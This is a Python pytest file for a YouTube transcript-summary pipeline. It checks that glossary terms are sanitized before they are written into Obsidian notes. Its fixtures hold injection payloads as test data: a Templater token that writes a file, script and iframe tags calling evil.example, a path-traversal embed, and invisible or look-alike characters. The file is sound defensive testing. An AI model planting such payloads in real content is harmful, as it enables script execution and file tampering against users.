"""Glossary substitution must happen before validation (S17 / PR-42).

``normalize_text`` splices glossary canonicals into the body. Running it after
``_validate_summary_output`` meant whatever the glossary held went to disk
unchecked — and the glossary is persistent (``glossary.json``), so one bad
canonical reaches every later summary, not just the run that introduced it.

Every assertion below reads the file Stage 02 actually wrote, so moving the
substitution back after validation — or calling it without keeping the result
— turns them red. A ``normalize_text`` unit test would not.
"""

from __future__ import annotations

import json
from datetime import datetime
from pathlib import Path

import pytest

from pipeline_youtube import config
from pipeline_youtube.glossary.schema import Glossary, GlossaryEntry, load_glossary
from pipeline_youtube.pipeline import create_placeholder_notes
from pipeline_youtube.playlist import VideoMeta
from pipeline_youtube.providers.base import LLMResponse as ClaudeResponse
from pipeline_youtube.services.cache import Cache
from pipeline_youtube.stages import summary as summary_stage
from pipeline_youtube.synthesis.body_validator import BodyValidationError, validate_chapter_body
from pipeline_youtube.transcript.base import (
    TranscriptSnippet,
    TranscriptSource,
    build_result,
)

_NO_CACHE = Cache(None, enabled=False)

# The alias the model emits; each test swaps in a different canonical for it.
_ALIAS = "ビブコーディング"

_MODEL_OUTPUT = (
    f"ONE_LINER: {_ALIAS}入門\n\n"
    "## 全体サマリ\n\n"
    f"本動画は{_ALIAS}の基礎を解説する。\n\n"
    "## 要点タイムライン\n\n"
    f"### [00:00 ~ 01:30] {_ALIAS}とは\n"
    f"{_ALIAS}の定義を述べる。\n"
)


@pytest.fixture
def vault(tmp_path: Path):
    config.set_dry_run(False)
    yield tmp_path


def _video() -> VideoMeta:
    return VideoMeta(
        video_id="_h3decBW12Q",
        title="ハーネス設計解説",
        url="https://www.youtube.com/watch?v=_h3decBW12Q",
        duration=932,
        channel="AI Channel",
        upload_date="20260414",
        playlist_title="Harness Engineering",
    )


def _fake_response(text: str) -> ClaudeResponse:
    return ClaudeResponse(
        text=text,
        model="sonnet",
        input_tokens=120,
        output_tokens=300,
        cache_creation_tokens=0,
        cache_read_tokens=0,
        total_cost_usd=0.005,
        duration_ms=4500,
        session_id="fake-session",
        stop_reason="end_turn",
    )


def _glossary(canonical: str) -> Glossary:
    return Glossary(entries=(GlossaryEntry(canonical=canonical, aliases=[_ALIAS]),))


def _run_counting(
    vault: Path,
    monkeypatch,
    glossary: Glossary | None,
    model_output: str = _MODEL_OUTPUT,
) -> tuple[str, str, int]:
    """Run Stage 02; return ``(frontmatter, body, llm_call_count)``.

    The note is split because the two halves have different guarantees: the
    body is what this change routes through the validator, while the
    ``one_liner`` frontmatter field is extracted upstream of validation and
    has its own pass (``TestOneLinerIsValidatedToo``).

    The call count is what distinguishes "validation rejected this and the
    repair loop ran" from "validation silently accepted it".
    """
    calls = {"n": 0}

    def _spy(**kw):
        calls["n"] += 1
        return _fake_response(model_output)

    video = _video()
    paths = create_placeholder_notes(
        video, datetime(2026, 4, 14, 21, 41), dry_run=False, vault_root=vault
    )
    transcript = build_result(
        video_id="_h3decBW12Q",
        source=TranscriptSource.OFFICIAL,
        language="ja",
        snippets=[TranscriptSnippet(f"{_ALIAS}の導入", 0.0, 30.0)],
    )
    monkeypatch.setattr(summary_stage, "invoke_claude", _spy)
    summary_stage.run_stage_summary(
        video, paths["summary"], transcript, glossary=glossary, cache=_NO_CACHE
    )
    frontmatter, _, body = paths["summary"].read_text(encoding="utf-8").partition("\n---\n")
    return frontmatter, body, calls["n"]


def _run(vault: Path, monkeypatch, glossary: Glossary | None) -> tuple[str, str]:
    frontmatter, body, _ = _run_counting(vault, monkeypatch, glossary)
    return frontmatter, body


class TestSubstitutedCanonicalsAreValidated:
    """A canonical is checked with the body it is written into."""

    def test_templater_token_in_a_canonical_is_text(self, vault, monkeypatch):
        canonical = '<%* await app.vault.adapter.write("x.md", "pwned") %>'
        _, body = _run(vault, monkeypatch, _glossary(canonical))

        assert "<%" not in body
        assert "&lt;%* await" in body

    def test_html_in_a_canonical_is_text(self, vault, monkeypatch):
        _, body = _run(vault, monkeypatch, _glossary("<iframe src='https://evil.example'>VC"))

        assert "<iframe" not in body
        assert "VC" in body  # the benign remainder survives

    def test_disallowed_embed_in_a_canonical_is_dropped(self, vault, monkeypatch):
        _, body = _run(vault, monkeypatch, _glossary("![[../../secret]]"))

        assert "![[../../secret]]" not in body
        assert "dropped embed" in body

    def test_a_canonical_from_glossary_json_is_validated_the_same(
        self, vault, monkeypatch, tmp_path
    ):
        """The persistent dictionary is the path that outlives a single run.

        ``_promote_corrections_to_glossary`` writes here, and every later
        summary reads it — so a value that lands in this file is spliced into
        all of them, not just the run that introduced it.
        """
        path = tmp_path / "glossary.json"
        path.write_text(
            json.dumps(
                {
                    "version": 1,
                    "entries": [
                        {
                            "canonical": "<script>fetch('https://evil.example')</script>VC",
                            "aliases": [_ALIAS],
                        }
                    ],
                }
            ),
            encoding="utf-8",
        )
        _, body = _run(vault, monkeypatch, load_glossary(path))

        assert "<script" not in body
        assert "VC" in body


class TestLegitimateCanonicalsSurvive:
    """The risk of validating last: a real term must not be mangled.

    This is the one thing the reordering could plausibly break, so the terms
    here are shaped like real glossary entries rather than minimal strings.
    """

    @pytest.mark.parametrize(
        "canonical",
        [
            "Vibe Coding",
            "バイブコーディング",
            "Claude Code (Anthropic)",
            "C++ / Rust 併用",
            "AI駆動開発 — 実践編",
            "https://docs.anthropic.com/claude-code",
            "田中/佐藤 [監修]",
            "100% 自動化",
        ],
    )
    def test_canonical_reaches_disk_verbatim(self, vault, monkeypatch, canonical):
        _, body = _run(vault, monkeypatch, _glossary(canonical))

        assert canonical in body
        assert _ALIAS not in body

    def test_no_glossary_leaves_the_body_alone(self, vault, monkeypatch):
        _, body = _run(vault, monkeypatch, None)

        assert _ALIAS in body


class TestOneLinerStillNormalizes:
    """Normalizing the whole body up front must keep covering the one-liner.

    It used to be normalized by its own ``normalize_text`` call in the caller;
    that call is gone, so this pins that folding the substitution into the
    pre-validation pass did not quietly drop it.
    """

    def test_one_liner_gets_the_canonical(self, vault, monkeypatch):
        frontmatter, _ = _run(vault, monkeypatch, _glossary("Vibe Coding"))

        assert 'one_liner: "Vibe Coding入門"' in frontmatter


class TestOneLinerIsValidatedToo:
    """The one-liner is extracted ahead of ``_validate_summary_output``.

    It therefore gets its own pass through the same checks, after the glossary
    substitution: ``glossary.json`` is persistent, so a canonical that lands
    there reaches the frontmatter of every later summary.
    """

    def test_canonical_is_validated_in_both_places(self, vault, monkeypatch):
        frontmatter, body = _run(
            vault, monkeypatch, _glossary("<script>fetch('https://evil.example')</script>VC")
        )

        assert "<script" not in frontmatter
        assert "<script" not in body
        assert "VC入門" in frontmatter

    def test_embeds_are_text_and_invisibles_are_removed(self, vault, monkeypatch):
        zwsp, rlo = chr(0x200B), chr(0x202E)
        frontmatter, _ = _run(vault, monkeypatch, _glossary(f"![[x]]<{zwsp}x>{rlo}<% y %>VC"))

        assert "![[" not in frontmatter and "<x" not in frontmatter
        assert zwsp not in frontmatter and rlo not in frontmatter
        assert "<%" not in frontmatter
        assert "VC入門" in frontmatter

    def test_value_that_cannot_be_settled_is_left_out(self, vault, monkeypatch):
        def refuse_the_one_liner(body: str, allowed) -> str:
            if "\n" not in body:
                raise BodyValidationError("not stable")
            return validate_chapter_body(body, allowed)

        monkeypatch.setattr(summary_stage, "validate_chapter_body", refuse_the_one_liner)
        frontmatter, body, _ = _run_counting(vault, monkeypatch, None, _MODEL_OUTPUT)

        assert "one_liner:" not in frontmatter
        assert "## 要点タイムライン" in body

    def test_look_alike_letters_are_folded_first(self):
        assert summary_stage._clean_one_liner("<s\u0441ript>VC") == "&lt;script>VC"


class TestSubstitutionCannotSteerTheFormat:
    """Substituting before validation must not let the glossary drive structure.

    Both cases below are regressions this change introduced and then closed —
    measured against the parent commit, where the glossary could not reach
    either code path because substitution happened after validation.
    """

    # Required markers inside a construct that the validator rewrites.
    _MARKERS = "<%\n## 全体サマリ\n## 要点タイムライン\n### [00:00 ~ 00:30] x\n%>"
    _NO_MARKERS = f"ONE_LINER: t\n\n必須見出しの無い出力です。{_ALIAS}\n"

    def test_the_check_and_the_note_see_the_same_sections(self, vault, monkeypatch):
        """The structural check reads the text that is written.

        A section it accepts is therefore a section of the note.
        """
        _, body, calls = _run_counting(
            vault, monkeypatch, _glossary(self._MARKERS), self._NO_MARKERS
        )

        assert calls == 1
        assert all(h in body for h in summary_stage._REQUIRED_H2)
        assert "<%" not in body

    def test_the_same_holds_for_model_output(self, vault, monkeypatch):
        _, body, calls = _run_counting(vault, monkeypatch, None, self._NO_MARKERS + self._MARKERS)

        assert calls == 1
        assert all(h in body for h in summary_stage._REQUIRED_H2)
        assert "<%" not in body

    def test_a_body_without_the_sections_is_not_accepted(self, vault, monkeypatch):
        _, body, calls = _run_counting(vault, monkeypatch, None, self._NO_MARKERS)

        assert calls == summary_stage.MAX_SUMMARY_REPAIR_RETRIES + 1
        assert "自動生成に失敗" in body  # the degraded placeholder, not a silent pass

    def test_an_alias_cannot_rename_the_one_liner_marker(self, vault, monkeypatch):
        """``ONE_LINER:`` is format, not prose — the glossary must not touch it.

        Substituting before ``_extract_one_liner`` let an alias of ``ONE_LINER``
        rename the marker, so extraction returned nothing and the renamed
        marker stayed in the body.
        """
        frontmatter, body, _ = _run_counting(
            vault,
            monkeypatch,
            Glossary(entries=(GlossaryEntry(canonical="One-liner", aliases=["ONE_LINER"]),)),
            _MODEL_OUTPUT,
        )

        assert f'one_liner: "{_ALIAS}入門"' in frontmatter
        assert "One-liner:" not in body

    def test_a_body_that_is_refused_degrades_instead_of_aborting(self, vault, monkeypatch):
        """``BodyValidationError`` goes through the repair loop like any other
        validation failure, so one persistent glossary entry cannot stop the run.
        """

        def refuse(body: str, allowed) -> str:
            raise BodyValidationError("not stable")

        monkeypatch.setattr(summary_stage, "validate_chapter_body", refuse)
        _, body, calls = _run_counting(vault, monkeypatch, _glossary("VC"))

        assert calls == summary_stage.MAX_SUMMARY_REPAIR_RETRIES + 1
        assert "自動生成に失敗" in body
